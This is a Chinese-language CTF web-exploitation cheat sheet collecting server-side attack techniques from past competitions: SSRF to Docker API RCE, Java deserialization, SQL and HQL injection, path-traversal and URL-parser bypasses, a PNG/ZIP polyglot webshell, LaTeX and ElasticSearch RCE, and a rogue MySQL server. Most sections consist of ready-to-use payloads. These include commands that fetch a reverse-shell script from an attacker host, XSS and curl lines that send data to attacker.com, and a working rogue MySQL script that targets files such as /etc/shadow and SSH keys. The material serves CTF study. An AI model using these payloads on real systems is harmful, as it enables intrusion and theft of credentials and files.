# CTF Web - 高级服务端技术（第 2 部分）

## 目录
- [SSRF 到 Docker API RCE 攻击链（H7CTF 2025）](#ssrf-to-docker-api-rce-chain-h7ctf-2025)
- [通过 xsi:type 多态实现 Castor XML 反序列化（Atlas HTB）](#castor-xml-deserialization-via-xsitype-polymorphism-atlas-htb)
- [Apache ErrorDocument 表达式文件读取（Zero HTB）](#apache-errordocument-expression-file-read-zero-htb)
- [SQLite 文件路径遍历绕过字符串相等检查（Codegate 2013）](#sqlite-file-path-traversal-to-bypass-string-equality-codegate-2013)
- [通过不间断空格进行 HQL 注入（HackIM 2016）](#hql-injection-via-non-breaking-space-hackim-2016)
- [Base64 编码的路径遍历（Sharif CTF 2016）](#base64-encoded-path-traversal-sharif-ctf-2016)
- [Windows 8.3 短文件名路径遍历绕过（Tokyo Westerns 2016）](#windows-83-short-filename-path-traversal-bypass-tokyo-westerns-2016)
- [URL parse_url() @ 符号绕过（EKOPARTY CTF 2016）](#url-parse_url--symbol-bypass-ekoparty-ctf-2016)
- [通过 PNG/ZIP 多语言文件实现 PHP zip:// 包装器 LFI（PlaidCTF 2016）](#php-zip-wrapper-lfi-via-pngzip-polyglot-plaidctf-2016)
- [通过 Flask 错误页面从 XSS 到 SSTI 的攻击链（SECUINSIDE 2016）](#xss-to-ssti-chain-via-flask-error-pages-secuinside-2016)
- [INSERT INTO 双字段 SQLi 列偏移（CyberSecurityRumble 2016）](#insert-into-dual-field-sqli-column-shift-cybersecurityrumble-2016)
- [通过时间戳播种的 PRNG 伪造会话 Cookie（CyberSecurityRumble 2016）](#session-cookie-forgery-via-timestamp-seeded-prng-cybersecurityrumble-2016)
- [通过 parse_url/curl URL 解析差异实现 SSRF（33C3 CTF 2016）](#ssrf-via-parse_urlcurl-url-parsing-discrepancy-33c3-ctf-2016)
- [通过 mpost 受限 write18 绕过实现 LaTeX RCE（33C3 CTF 2016）](#latex-rce-via-mpost-restricted-write18-bypass-33c3-ctf-2016)
- [通过 SSRF 利用 ElasticSearch Groovy script_fields 实现 RCE（VolgaCTF 2017）](#elasticsearch-groovy-script_fields-rce-via-ssrf-volgactf-2017)
- [恶意 MySQL 服务器 LOAD DATA LOCAL 文件读取（VolgaCTF 2018）](#rogue-mysql-server-load-data-local-file-read-volgactf-2018)

另见：[server-side-advanced.md](server-side-advanced.md) 了解第 1 部分（ExifTool、Go rune/byte 不匹配、zip 符号链接遍历、路径遍历绕过、Flask/Werkzeug 调试、XXE 外部 DTD、WeasyPrint SSRF、MongoDB 正则注入、Pongo2 SSTI、ZIP PHP webshell、basename() 绕过、React Server Components Flight RCE）。

---

## SSRF 到 Docker API RCE 攻击链（H7CTF 2025）

**模式（Moby Dock）：** 存在 SSRF 漏洞的 Web 应用暴露了端口 2375 上未认证的 Docker daemon API。通过一个内部代理端点串联 SSRF 以中继 POST 请求并实现 RCE。

**第 1 步 — 通过 SSRF 发现内部服务：**
```bash
# Enumerate localhost ports through SSRF
curl "http://target/validate?url=http://localhost:2375/version"
curl "http://target/validate?url=http://localhost:8090/docs"
```

**第 2 步 — 通过 Docker archive 端点从运行中的容器提取文件：**
```bash
# List containers
curl "http://target/validate?url=http://localhost:2375/containers/json"

# Read files from container filesystem (returns tar archive)
curl "http://target/validate?url=http://localhost:2375/v1.51/containers/<container_id>/archive?path=/flag.txt"
```

**第 3 步 — 通过 Docker exec API 执行命令（需要 POST 中继）：**

当 SSRF 只允许 GET 请求时，寻找能够中继 POST 请求的内部端点（例如 `/request?method=post&data=...&url=...`）。

```bash
# 1. Create exec instance
curl "http://target/validate?url=http://localhost:8090/request?method=post\
&data={\"AttachStdout\":true,\"Cmd\":[\"cat\",\"/flag.txt\"]}\
&url=http://localhost:2375/v1.51/containers/<id>/exec"
# Returns: {"Id": "<exec_id>"}

# 2. Start exec instance
curl "http://target/validate?url=http://localhost:8090/request?method=post\
&data={\"Detach\":false,\"Tty\":false}\
&url=http://localhost:2375/v1.51/exec/<exec_id>/start"
```

**获取反弹 shell：**
```bash
# 1. Download shell script into container
# Cmd: ["wget", "http://attacker/shell.sh", "-O", "/tmp/shell.sh"]

# 2. Execute with sh (not bash — busybox containers lack bash)
# Cmd: ["sh", "/tmp/shell.sh"]
```

**用于利用的关键 Docker API 端点：**
| 端点 | 方法 | 用途 |
|----------|--------|---------|
| `/version` | GET | 确认 Docker API 访问 |
| `/containers/json` | GET | 列出运行中的容器 |
| `/containers/<id>/archive?path=<path>` | GET | 提取文件（tar 格式） |
| `/containers/<id>/exec` | POST | 创建 exec 实例 |
| `/exec/<id>/start` | POST | 运行 exec 实例 |
| `/images/json` | GET | 列出可用镜像 |
| `/containers/create` | POST | 创建新容器 |

**关键洞察：** 端口 2375 上未认证的 Docker daemon 可提供完整的容器控制权。当 SSRF 仅支持 GET 时，寻找能够转发 POST 请求的内部代理或请求中继端点。在最小化容器（busybox、alpine）中使用 `sh` 而非 `bash`。

---

## 通过 xsi:type 多态实现 Castor XML 反序列化（Atlas HTB）

**模式：** 没有映射文件的 Castor XML `Unmarshaller` 会信任 `xsi:type` 属性，从而允许实例化任意 Java 类。

**攻击链：** `xsi:type` → `PropertyPathFactoryBean` + `SimpleJndiBeanFactory` → JNDI/RMI → ysoserial JRMP 监听器 → `CommonsBeanutils1` gadget → RCE

**要求：** Java 11（非 17+）—— 由于模块访问限制，ysoserial gadget 在 Java 17+ 上会失败。

**使用 Spring bean 进行 RMI 回调的 XML payload 示例：**
```xml
<data xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"
      xmlns:java="http://java.sun.com">
  <item xsi:type="java:org.springframework.beans.factory.config.PropertyPathFactoryBean">
    <targetBeanName>
      <item xsi:type="java:org.springframework.jndi.support.SimpleJndiBeanFactory">
        <shareableResources>rmi://ATTACKER:1099/exploit</shareableResources>
      </item>
    </targetBeanName>
    <propertyPath>foo</propertyPath>
  </item>
</data>
```

```bash
# Start ysoserial JRMP listener
java -cp ysoserial.jar ysoserial.exploit.JRMPListener 1099 CommonsBeanutils1 'bash -c {echo,BASE64_PAYLOAD}|{base64,-d}|{bash,-i}'
```

**关键洞察：** 没有显式映射文件的 Castor XML 实际上就是一个基于 XML 的反序列化 sink。`xsi:type` 属性就像 Java 的 `ObjectInputStream` 一样——classpath 上的任何类都可以被实例化。检查 `pom.xml` 中的 `castor-xml`、`commons-beanutils` 和 `commons-collections` 依赖。通过 RMI（Remote Method Invocation）的 JNDI（Java Naming and Directory Interface）提供了回调机制。

**检测：** 使用 Castor XML 进行反序列化的 Java 应用，`castor-xml` 位于 `pom.xml` 中，以及 `commons-beanutils`/`commons-collections` 依赖。

---

## Apache ErrorDocument 表达式文件读取（Zero HTB）

**模式：** Apache 的 `ErrorDocument` 指令配合表达式语法可在 Apache 层面读取文件，绕过 PHP 引擎禁用。

**要求：** 用户目录配置中有 `AllowOverride FileInfo`。

**攻击链：**
1. 通过 SFTP（Secure File Transfer Protocol）上传 `.htaccess` 到子目录：
```apache
ErrorDocument 404 "%{file:/etc/passwd}"
```
2. 请求该目录下一个不存在的 URL 以触发 404 处理器
3. 通过 `cat -v` 读取 PHP 源码以查看原始内容：
```apache
ErrorDocument 404 "%{file:/var/www/html/stats.php}"
```

**关键洞察：** 即使 `php_admin_flag engine off` 禁用了用户目录中的 PHP 执行，此方法仍然有效。`%{file:...}` 表达式由 Apache 本身求值，而非 PHP——因此 PHP 禁用标志无关紧要。

**检测：** 启用了 `mod_userdir`、`AllowOverride FileInfo`，且子目录中的 `.htaccess` 可写。

---

## SQLite 文件路径遍历绕过字符串相等检查（Codegate 2013）

**模式：** PHP 代码通过字符串相等检查阻止某个特定输入值，随后将输入插入到文件系统路径中。路径规范化会绕过字符串检查，同时仍解析到被阻止的资源。

**存在漏洞的代码：**
```php
if ($_POST['name'] == "GM") die("you can not view&save with 'GM'");
$db = sqlite_open("/var/game_db/gamesim_" . $_SESSION['scrap'] . ".db");
```

**利用：** 将 `name` 设为 `/../gamesim_GM` —— 这不会通过 `== "GM"` 检查，但构造出的路径 `/var/game_db/gamesim_/../gamesim_GM.db` 会规范化为 `/var/game_db/gamesim_GM.db`。

```bash
curl -X POST -b 'session=...' \
  -d 'name=/../gamesim_GM' \
  'http://target/view.php'
```

**关键洞察：** 只要用户输入随后被用于会经历规范化的文件系统路径，针对用户输入的字符串相等检查就会被绕过。`../` 序列对字符串比较不可见，却会被操作系统解析。只要用户输入既通过字符串比较进行校验又被插入到文件路径、数据库路径或 URL 中，就留意这种模式。

---

## 通过不间断空格进行 HQL 注入（HackIM 2016）

Hibernate Query Language 会阻止子查询。通过利用 HQL 解析器与底层数据库（H2）之间的字符编码差异来绕过：

- HQL 解析器将不间断空格（U+00A0）视为普通字符（把 token 拼接成一个词）
- H2 数据库将 U+00A0 解释为空白字符（正常分隔 token）

**关键洞察：** 将 SQL 子查询中的空格替换为 U+00A0，以将其偷运过 HQL 校验。

```python
val = u'\u00a0'  # non-breaking space
# HQL sees: "selectXflagXfromXflagXlimitX1" (one token)
# H2 sees:  "select flag from flag limit 1" (valid SQL)
payload = u"' and (cast(concat('->', (select{0}flag{0}from{0}flag{0}limit{0}1)) as int))=0 or ''='".format(val)
```

基于错误的提取：将结果转换为 int 会触发包含 flag 值的错误。

---

## Base64 编码的路径遍历（Sharif CTF 2016）

当文件包含使用 base64 编码的文件名作为参数时：

```text
file.php?page=aGVscC5wZGY=    (decodes to "help.pdf")
```

将遍历 payload 编码为 base64：

```python
import base64
# ../index.php
print(base64.b64encode(b"../index.php").decode())  # Li4vaW5kZXgucGhw
# ../../etc/passwd
print(base64.b64encode(b"../../etc/passwd").decode())  # Li4vLi4vZXRjL3Bhc3N3ZA==
```

**关键洞察：** Base64 编码会吸收路径遍历字符（`../`），过滤器可能会阻止其原始形式。

---

## Windows 8.3 短文件名路径遍历绕过（Tokyo Westerns 2016）

在 Windows 上，长文件名的文件会自动生成 8.3 短名称别名。当黑名单检查完整文件名时，短名称可以绕过过滤器。

```text
# Blacklisted file: file_list (e.g., readfile('file_list') is blocked)
# Windows 8.3 short name: file_l~1

# Bypass:
GET /read?file=file_l~1

# How 8.3 names are generated:
# - First 6 chars of name (minus spaces/special chars) + ~1
# - Extension truncated to 3 chars
# Examples:
#   "file_list.txt"     -> "FILE_L~1.TXT"
#   "longfilename.html" -> "LONGFI~1.HTM"
#   "program files"     -> "PROGRA~1"

# Discovery: use dir /x on Windows to list short names
# dir /x C:\path\to\files\
```

**关键洞察：** Windows NTFS 为兼容性会自动生成 8.3 短文件名。检查完整文件名的黑名单会漏掉短别名。此绕过适用于任何启用了 8.3 名称生成（默认开启）的 Windows Web 服务器（IIS、WAMP 等）。

---

## URL parse_url() @ 符号绕过（EKOPARTY CTF 2016）

PHP 的 `parse_url()` 将 `@` 符号视为 userinfo 分隔符，`@` 之前的所有内容解释为凭据，之后的所有内容解释为主机。这可用于绕过 URL 校验。

```php
// Server validates URL host must be ctf.example.com
// parse_url("http://attacker.com@ctf.example.com/")
//   -> host: ctf.example.com (passes validation)

// But wget/curl follow RFC and connect to attacker.com:
// wget "http://attacker.com@ctf.example.com/"
//   -> Actually connects to: attacker.com

// Exploit for URL shortener/fetcher:
$url = "http://{$attacker_ip}@ctf.ekoparty.org/?";
// parse_url() sees host = ctf.ekoparty.org (passes whitelist)
// wget connects to $attacker_ip (attacker-controlled)

// Check attacker's Apache logs for the flag in User-Agent or request
```

**关键洞察：** `parse_url()` 与实际 HTTP 客户端（wget、curl、浏览器）对 URL 中 `@` 的处理存在分歧。`parse_url()` 提取 `@` 之后的主机，而 HTTP 客户端可能连接到 `@` 之前的主机。此 SSRF 载体可绕过域名白名单校验。

---

## 通过 PNG/ZIP 多语言文件实现 PHP zip:// 包装器 LFI（PlaidCTF 2016）

**模式（pixelshop）：** PHP `include()` 会追加 `.php` 扩展名（现代 PHP 上没有空字节）。上传被限制为合法图像（.png）。使用 `zip://` 包装器包含嵌入在 PNG 文件内的 ZIP 归档中的 PHP 代码。

1. 使用 `php://filter/read=convert.base64-encode/resource=` 泄露源文件并理解包含逻辑
2. 上传一张合法 PNG 图像，在服务器上获得已知文件名
3. 将 ZIP 归档注入 PNG 的调色板数据中（ZIP 格式从文件末尾读取头部，因此一个合法 PNG 可以同时是合法的 ZIP）：

```python
import binascii, requests, struct

def craft_png_zip_polyglot(php_payload):
    """Craft a ZIP payload to inject into PNG palette bytes."""
    # ZIP stores its central directory at the end of the file
    # Calculate offsets based on the known PNG prefix length
    # The ZIP's local file header offset points into the palette region
    # php_payload goes inside the ZIP as "s.php"

    # Pre-built ZIP with s.php containing: <?=`$_GET[a]`?>
    zip_hex = (
        "504B0304140000000800"  # Local file header
        # ... compressed PHP shell ...
        "504B01021400140000000800"  # Central directory
        # ... points back to local header at palette offset ...
        "504B0506000000000100010033000000690000000000"  # End of central directory
    )
    return zip_hex

def inject_payload(image_key, payload_hex):
    """Use the image editor API to set palette bytes containing the ZIP."""
    palette_bytes = binascii.unhexlify(payload_hex)
    # Convert to RGB triplets for palette API
    colors = []
    for i in range(0, len(palette_bytes), 3):
        chunk = palette_bytes[i:i+3].ljust(3, b'\x00')
        colors.append(f'"#{chunk[0]:02x}{chunk[1]:02x}{chunk[2]:02x}"')
    palette_json = ",".join(colors)
    # POST to save endpoint with crafted palette
    requests.post(f"{base_url}?op=save", data={
        "imagekey": image_key,
        "savedata": f'{{"pal": [{palette_json}], "im": [{",".join(["0"]*1024)}]}}'
    })
```

4. 通过 zip:// 包装器包含嵌入的 PHP 文件：
```text
http://target/?op=zip://uploads/HASH.png%23s
```
这会解压 `HASH.png`（它同时也是一个合法的 ZIP）并包含其中的 `s.php`。

**关键洞察：** ZIP 文件将其中央目录存储在末尾，因此任何文件格式都可以追加（或嵌入）一个合法的 ZIP 而不破坏原有格式。`zip://` PHP 包装器忽略文件扩展名，按内容解压。PNG 调色板数据提供了可控的连续字节，非常适合嵌入小型 ZIP payload。这绕过了：(a) 文件扩展名限制（.php → .png），(b) 图像校验（文件仍是合法 PNG），(c) 元数据剥离（调色板数据是结构性的，而非元数据）。

---

## 通过 Flask 错误页面从 XSS 到 SSTI 的攻击链（SECUINSIDE 2016）

**模式（SBBS）：** Flask 应用使用 `render_template_string()` 渲染 404 错误消息，并插入了请求 URL。错误页面仅在 localhost 请求时出现。串联 XSS → localhost 请求 → 错误页面中的 SSTI。

1. Flask 错误处理器直接将 URL 插入模板：
```python
@app.errorhandler(404)
def not_found(e=None):
    message = "%s was not found on the server." % request.url
    return render_template_string(template % message), 404
```

2. 错误页面仅对 127.0.0.1 渲染（外部 IP 得到 nginx 404）

3. XSS payload 触发带有 SSTI 的 localhost 请求：
```javascript
<script>
function hack(url, callback){
    var x = new XMLHttpRequest();
    x.onreadystatechange = function(){
        if (x.readyState == 4)
            window.open('http://attacker.com/exfil?' + x.responseText, '_self', false)
    }
    x.open("GET", url, true);
    x.send();
}
hack("/{{ config.from_object('admin.app') }}{{ config.FLAG }}")
</script>
```

4. `config.from_object('module.path')` 加载应用配置，包括密钥

**关键洞察：** Flask 的模板全局变量并不直接暴露 `app` 对象，但 `config.from_object()` 可以将任意 Python 模块加载到 config 字典中，使其属性可通过 `{{ config.KEY }}` 访问。XSS 到 SSTI 的攻击链绕过了两个限制：(a) SSTI 仅在 localhost 错误页面上有效，(b) 模板全局变量缺少对 app 的直接访问。在错误处理器中寻找带有用户可控输入的 `render_template_string()`。

---

## INSERT INTO 双字段 SQLi 列偏移（CyberSecurityRumble 2016）

**模式（Illuminati）：** INSERT 查询有两个可注入字段（subject：40 字符限制；message：无限制）。跨两个字段串联注入以绕过长度限制。

```sql
-- Original query:
INSERT INTO requests (id, "$subject", "$message")

-- Subject (40 chars max):
theSubject",concat(

-- Message (unlimited):
,(select group_concat(table_name) from information_schema.tables)))#

-- Result:
INSERT INTO requests (id, "theSubject",concat("",(select group_concat(...))))#"...")
```

`concat("", (select ...))` 将子查询结果包装为 subject 列的字符串值，当用户查看自己的消息时即可看到。

**关键洞察：** 当 INSERT 查询有多个可注入字段但其中一个有长度限制时，用受限字段打开一个 `concat(` 表达式，再用无限制字段以任意子查询闭合它。这种“列偏移”技术把数据提取从长度受限的字段转移到不受限的字段。也可用于 `CASE WHEN` 或其他跨字段边界延伸的 SQL 表达式。

---

## 通过时间戳播种的 PRNG 伪造会话 Cookie（CyberSecurityRumble 2016）

**模式（Illuminati）：** 会话 cookie 构造为 `random_int-user_id`，其中 `random_int` 以用户上次登录时间戳作为种子。通过 SQLi 提取管理员的登录时间戳，重现 PRNG 以伪造其 cookie。

```python
import random

# 1. Extract admin login timestamp via SQLi
admin_timestamp = 1229569179  # from: SELECT last_login FROM users WHERE id=209

# 2. Seed PRNG with timestamp
random.seed(admin_timestamp)

# 3. Generate the same random int the server produced
cookie_random = random.randint(0, 2**31)

# 4. Forge admin cookie
admin_cookie = f"{cookie_random}-209"
# Result: "1229569179-209"
```

**关键洞察：** 用作会话 token PRNG 种子的时间戳会形成确定性的预言机。如果登录时间戳泄露（通过 SQLi、错误消息或 API 响应），整个 token 就可被复现。只要会话随机性依赖单个可预测的种子值（时间、PID、计数器），就会出现这种模式。检查会话生成代码中是否存在 `random.seed(time())` 或 `srand(time(NULL))`。

---

## 通过 parse_url/curl URL 解析差异实现 SSRF（33C3 CTF 2016）

**模式（list0r）：** PHP `parse_url()` 与 curl 对包含多个 `@` 符号的 URL 解释不同。URL `http://what:ever@127.0.0.1:80@allowed.host/path` 会让 PHP 看到 `host = allowed.host`（通过 CIDR/域名白名单检查），而 curl 解析为 `127.0.0.1:80`（将第二个 `@` 视为字面量），从而实现到 localhost 的 SSRF。

```php
// PHP parse_url behavior:
parse_url("http://what:ever@127.0.0.1:80@allowed.host/path");
// => ['host' => 'allowed.host', 'user' => 'what', ...]

// curl behavior with same URL:
// Connects to 127.0.0.1:80 (first @ delimits credentials)
// "ever@127.0.0.1:80" parsed as password, but curl connects to first IP

// Exploit: bypass CIDR blacklist by making parse_url see whitelisted host
$url = "http://x:x@127.0.0.1:80@" . $allowed_domain . "/secret/flag";
// parse_url sees $allowed_domain -> passes check
// curl connects to 127.0.0.1:80 -> SSRF achieved
```

**关键洞察：** URL 解析器对如何处理多个 `@` 符号存在分歧。这与单 `@` 绕过（EKOPARTY 2016）不同——这里的双 `@` 利用了另一种解析歧义：`parse_url` 把最后一个 `@` 当作 userinfo 分隔符，而 curl 使用第一个。面对基于 URL 的 SSRF 过滤器时，应测试这两种变体。

---

## 通过 mpost 受限 write18 绕过实现 LaTeX RCE（33C3 CTF 2016）

**模式（pdfmaker）：** 当 `pdflatex` 以受限模式运行 `write18`（仅允许 `mpost` 等白名单命令）时，利用 `mpost` 的 `-tex` 标志指定替代的 TeX 处理器——将其设为 `bash -c (command)` 即可实现 shell 执行。由于 mpost 的参数解析会剥离空格，使用 `${IFS}` 作为空格的替代。

```latex
% Create a MetaPost file via LaTeX
\begin{filecontents}{test.mp}
beginfig(1); endfig; end;
\end{filecontents}

% Execute mpost with bash as the "TeX processor"
\immediate\write18{mpost -ini "-tex=bash -c (cat${IFS}/flag)>out.log" "test.mp"}

% Read the output back into the PDF
\input{out.log}
```

**关键洞察：** `mpost` 被受限 `write18` 列入白名单，因为 MetaPost 图表需要它。但其 `-tex` 标志允许将任意程序指定为“TeX 处理器”，包括 `bash`。这把受限的 shell escape 转变为完整的 RCE。`${IFS}` 用于替换空格，以便在带引号的参数中生效。

---

## 通过 SSRF 利用 ElasticSearch Groovy script_fields 实现 RCE（VolgaCTF 2017）

**模式：** 当 SSRF 能访问内部 ElasticSearch 实例（默认端口 9200）时，`script_fields` 中的 Groovy 脚本可实现远程代码执行。5.0 之前的 ElasticSearch 版本默认允许内联 Groovy 脚本。

```bash
# SSRF payload to ElasticSearch internal API
curl 'http://localhost:9200/_search' -d '{
  "script_fields": {
    "exec": {
      "script": "java.lang.Math.class.forName(\"java.lang.Runtime\").getRuntime().exec(\"id\").getText()"
    }
  }
}'

# Read a specific file
curl 'http://localhost:9200/_search' -d '{
  "script_fields": {
    "read": {
      "script": "new java.io.File(\"/flag.txt\").text"
    }
  }
}'

# For blind RCE, exfiltrate via curl upload
curl 'http://localhost:9200/_search' -d '{
  "script_fields": {
    "exfil": {
      "script": "java.lang.Math.class.forName(\"java.lang.Runtime\").getRuntime().exec(\"curl --upload-file /flag attacker.com:4042\").getText()"
    }
  }
}'
```

**通过 SSRF（为 GET 参数进行 URL 编码）：**
```python
import requests
import urllib.parse

es_payload = '{"script_fields":{"exec":{"script":"new java.io.File(\\"/flag.txt\\").text"}}}'
ssrf_url = f"http://localhost:9200/_search?source={urllib.parse.quote(es_payload)}&source_content_type=application/json"

# Through SSRF endpoint
r = requests.get(f"http://target/fetch?url={urllib.parse.quote(ssrf_url)}")
print(r.text)
```

**检测：** SSRF 漏洞 + 端口 9200 上的内部服务。用 `http://localhost:9200/`（返回 ES 版本信息）或 `http://localhost:9200/_cat/indices`（列出索引）确认。

**关键洞察：** ElasticSearch 5.0 之前通过 `_search` API 暴露了 Groovy 脚本。即使没有直接访问权限，指向端口 9200 的 SSRF 也能通过 `script_fields` 实现完整 RCE。现代 ES 版本默认禁用了内联脚本。测试 SSRF 时始终探测端口 9200——ElasticSearch 是一种常见的内部服务，具备强大的脚本执行能力。

---

### 恶意 MySQL 服务器 LOAD DATA LOCAL 文件读取（VolgaCTF 2018）

**模式：** 当服务以启用 `LOAD DATA LOCAL` 的方式连接到你所控制的 MySQL 服务器时，发送一个恶意响应，请求从客户端机器读取任意文件。MySQL 协议允许服务器在 `LOAD DATA LOCAL INFILE` 握手期间请求客户端发送任意本地文件，而不管客户端原本打算执行什么查询。

**工作原理：**
1. 受害者应用连接到攻击者控制的 MySQL 服务器（例如通过 SSRF 或错误配置的数据库主机）
2. 攻击者服务器正常完成握手
3. 当客户端发送任意查询时，恶意服务器以文件传输请求包作为响应
4. 客户端读取所请求的本地文件并将其内容发送给服务器

```python
# Rogue MySQL server — simplified core logic
import socket

server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
server.bind(('0.0.0.0', 3306))
server.listen(1)
conn, addr = server.accept()

# Send server greeting (MySQL handshake)
greeting = bytes.fromhex(
    '4a0000000a352e362e32382d'  # version 5.6.28
    '307562756e747530'          # ubuntu0
    '2e31342e30342e31'          # .14.04.1
    '001d000000'                # connection id
    '2a5e2a683e6a2b29'          # auth plugin data part 1
    '00fff70800'                # capability flags
    '210000000000000000000000'  # more fields
    '00'
    '282a4e3b3a592635254a2944'  # auth plugin data part 2
    '00'
)
conn.send(greeting)

# Receive client auth response
conn.recv(4096)

# Send OK packet (auth success)
conn.send(bytes.fromhex('0700000200000002000000'))

# Wait for client to send a query
conn.recv(4096)

# Check client capability bit "Can Use LOAD DATA LOCAL: Set"
# Send rogue file read request for /etc/passwd
dump_etc_passwd = bytes.fromhex('0c000001fb2f6574632f706173737764')
conn.send(dump_etc_passwd)  # rogue MySQL file read request

# Receive file contents from client
file_data = conn.recv(65535)
print(f"[+] Received file contents:\n{file_data.decode(errors='replace')}")

conn.close()
```

**可请求的有用文件：**
```text
/etc/passwd                    # User enumeration
/etc/shadow                    # Password hashes (if client runs as root)
/proc/self/environ             # Environment variables with secrets
/var/www/html/config.php       # Application config with DB credentials
/home/user/.ssh/id_rsa         # SSH private keys
/flag.txt                      # CTF flag
```

**关键洞察：** 恶意 MySQL 服务器可以通过 LOAD DATA LOCAL 协议请求连接的客户端发送任意本地文件，而不管客户端原本打算执行什么查询。之所以可行，是因为 MySQL 协议允许服务器以文件传输请求响应客户端的任何查询。留意那些你可以控制服务所连接的 MySQL 主机的挑战（SSRF、配置注入、DNS 重绑定）。客户端必须启用 `LOAD DATA LOCAL`（许多 MySQL 客户端库默认启用）。
